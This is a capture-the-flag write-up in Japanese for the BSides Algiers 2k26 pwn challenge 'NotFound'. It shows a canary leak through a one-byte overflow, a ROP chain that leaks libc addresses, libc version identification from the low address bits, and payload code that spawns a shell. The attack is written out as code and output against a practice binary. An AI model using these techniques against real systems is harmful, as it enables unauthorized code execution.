---
title: "libc なしで ret2libc を通す｜BSides Algiers 2k26 NotFound writeup"
slug: bsides-2k26-not-found
date: 2026-12-19
kind: writeup
field: security
summary: libc が配られない ret2libc の問題。1 バイトのはみ出しでカナリアを漏らし、関数の番地の下位 12 ビットから libc の版を特定して、system("/bin/sh") を呼ぶまでの記録。
comment: "libc が配られなくても、下位 12 ビットから版は当てられる。ないものは推測で埋めるっていう感覚が大事。"
draft: false
status: "🟢 公開中（2026/12/19）"
---

BSides Algiers 2k26 CTF の pwn の問題「NotFound」の writeup。libc が配られないので、漏らした番地の下 3 桁から版を割り出すのが主題。

> I just started learning pwn. They said this one is easy, but we lost libc.
> I don't know what to do. Can you help me?

- 接続先: `nc pwn-notfound.challenges.bsides.shellmates.club 11407`
- 配布物: `chall`（x86-64 ELF、PIE なし）・`main.c` だけ。**libc は配られない**
- タグ: pwn, rop, ret2libc, libc-database
- フラグ: `shellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}`

## 最初に見たもの

```c
void gadgets() {
    __asm__("pop %rdi; ret");          // 第 1 引数を入れる小片を置いてくれている
}

void vuln() {
    char buf[40];
    printf("Name: ");
    read(0, buf, 41);                  // (1) 1 バイトだけはみ出す
    printf("Hello, %s\n", buf);
    puts("We lost our library. Can you find it?");
    printf("> ");
    read(0, buf, 0x200);               // (2) 大きくはみ出す
    puts("Not found.");
}
```

逆アセンブルで分かること:

```plain
401291: movq %fs:0x28, %rax        ← カナリアあり
40129a: movq %rax, -0x8(%rbp)      ← カナリアは rbp-8
4012b4: leaq -0x30(%rbp), %rax     ← buf は rbp-0x30
4011d1: popq %rdi ; retq           ← pop rdi; ret
```

- `buf`（40 バイト）のすぐ後ろがカナリア、その後ろが保存された rbp、その後ろが戻り先。
- PLT: `puts` = `0x401080`。GOT: `puts` = `0x404018`、`printf` = `0x404028`、`read` = `0x404030`、`setvbuf` = `0x404038`。

## 穴

1. 1 回目の `read` は 41 バイト。41 バイト目は**カナリアの最下位バイト**にあたる。カナリアの最下位は必ず 0（文字列の終端として働かせるため）なので、ここを 0 以外で潰すと、`printf("%s")` が止まらずにカナリアの残り 7 バイトまで出してしまう。
2. 2 回目の `read` は 0x200 バイト。カナリアを正しい値で書き戻せば、戻り先以降を自由に書ける。

## 攻め方

### 1. カナリアを漏らす

`A` × 41 を送る。返ってくる `Hello, AAAA…` の 41 文字のあとの 7 バイトがカナリアの上位 7 バイト、その後ろが保存された rbp。

```python
s.sendall(b"A" * 41)
out = ru(s, b"> ")
i = out.index(b"A" * 41) + 41
rest = out[i:out.index(b"\nWe lost")]
canary = b"\x00" + rest[:7]
rbp = rest[7:].ljust(8, b"\x00")[:8]
```

### 2. libc の番地を漏らして `vuln` に戻る

`puts(GOT の番地)` を呼ぶと、GOT に入っている libc の関数の番地が文字として出る。

```python
chain = b""
for n in ("puts", "printf", "read", "setvbuf", "__libc_start_main"):
    chain += p64(POP_RDI) + p64(GOT[n]) + p64(PUTS_PLT)
payload = b"B" * 40 + p64(canary) + p64(rbp) + chain + p64(VULN)
```

```plain
puts              0x7f0983adada0
printf            0x7f0983aba680
read              0x7f0983b6e8a0
setvbuf           0x7f0983adb540
__libc_start_main 0x7f0983a83dc0
```

### 3. libc の版を特定する

番地は毎回変わるが、libc はページ（0x1000）単位で置かれるので、**下位 12 ビットは変わらない**。この「下 3 桁」の組み合わせで版が決まる。公開の libc データベース（libc.rip）に投げた。

```plain
$ curl -X POST https://libc.rip/api/find -H 'Content-Type: application/json' \
    -d '{"symbols":{"puts":"da0","printf":"680","read":"8a0","setvbuf":"540","__libc_start_main":"dc0"}}'
```

結果は 1 件に絞れた: **`libc6_2.35-0ubuntu3.18_amd64`**。

| 記号 | オフセット |
| --- | --- |
| `puts` | 0x80da0 |
| `system` | 0x50d00 |
| `"/bin/sh"` | 0x1d8678 |

フラグの文面（last nibbles = 下位の桁で見つける）がこの手順のこと。

### 4. `system("/bin/sh")`

`vuln` に戻ってきた 2 周目で、もう一度あふれさせる。カナリアは同じプロセスの中では変わらない。

```python
base = puts - 0x80da0
payload = b"D" * 40 + p64(canary) + p64(rbp) \
        + p64(RET) + p64(POP_RDI) + p64(base + 0x1d8678) + p64(base + 0x50d00)
```

先頭の `ret`（`0x4011d2`）は、スタックを 16 バイト境界に合わせるため。`system` の中の `movaps` は、`rsp` が 16 の倍数でないと落ちる。

数え方: 戻り先の置き場を 0 番として、関数の番地が**奇数番目**に来ればよい。`ret`(0) `pop rdi`(1) `"/bin/sh"`(2) `system`(3) で 3 番目。

## 実行結果

```plain
canary 0x964f502c8965c800 puts 0x7f0cdb1edda0 libc base 0x7f0cdb16d000
Not found.
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
-r--r--r-- 1 root ctf     52 Dec 14 22:55 flag.txt
shellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}
```

## つまずいた点

- カナリアの上位 7 バイトにたまたま 0 が混ざると、`%s` がそこで切れて 7 バイト取れない（確率は 7/256 ほど）。1 回これに当たった。つなぎ直せば通る。
- libc のベースを出したら、下位 12 ビットが 0 になっているかを必ず確かめる（`assert base & 0xfff == 0`）。なっていなければ版が違う。

## 学び

- libc が配られなくても、関数の番地を 2〜3 個漏らせば、下位 12 ビットから版を特定できる。
- 1 つしか漏らさないと候補が多く残る。5 つ投げたら 1 件になった。
